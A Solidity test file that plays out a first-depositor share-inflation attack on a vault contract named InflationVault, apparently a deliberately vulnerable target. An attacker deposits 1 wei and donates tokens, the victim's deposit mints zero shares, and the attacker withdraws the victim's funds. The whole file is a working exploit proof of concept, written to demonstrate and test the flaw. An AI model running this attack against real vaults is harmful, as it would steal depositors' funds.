// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import { InflationVault } from "../src/InflationVault.sol";

// Minimal cheatcode surface; no external dependency.
interface Vm {
    function prank(address msgSender) external;
}

contract MockToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) {
            require(allowed >= amount, "allowance");
            allowance[from][msg.sender] = allowed - amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// @notice First-depositor inflation: attacker deposits 1 wei, donates, the
/// victim's deposit mints 0 shares, and the attacker exits with the vault.
contract FirstDepositorTest {
    Vm private constant vm =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 private constant VICTIM_DEPOSIT = 1000 ether;

    function test_firstDepositorInflatesSharePrice() public {
        MockToken token = new MockToken();
        InflationVault vault = new InflationVault(address(token));

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        uint256 donation = VICTIM_DEPOSIT + 1;

        token.mint(attacker, 1 + donation);
        token.mint(victim, VICTIM_DEPOSIT);

        vm.prank(attacker);
        token.approve(address(vault), type(uint256).max);
        vm.prank(attacker);
        vault.deposit(1); // first deposit -> 1 share
        vm.prank(attacker);
        token.transfer(address(vault), donation);

        require(vault.totalSupply() == 1, "attacker share");
        require(token.balanceOf(address(vault)) == 1 + donation, "vault inflated");

        vm.prank(victim);
        token.approve(address(vault), VICTIM_DEPOSIT);
        vm.prank(victim);
        uint256 victimShares = vault.deposit(VICTIM_DEPOSIT);

        require(victimShares == 0, "victim minted shares");
        require(vault.balanceOf(victim) == 0, "victim balance");
        require(token.balanceOf(victim) == 0, "victim lost deposit");

        vm.prank(attacker);
        uint256 out = vault.withdraw(1);

        require(out == 2 * VICTIM_DEPOSIT + 2, "attacker redeemed");
        require(token.balanceOf(attacker) == out, "attacker profit");
    }
}
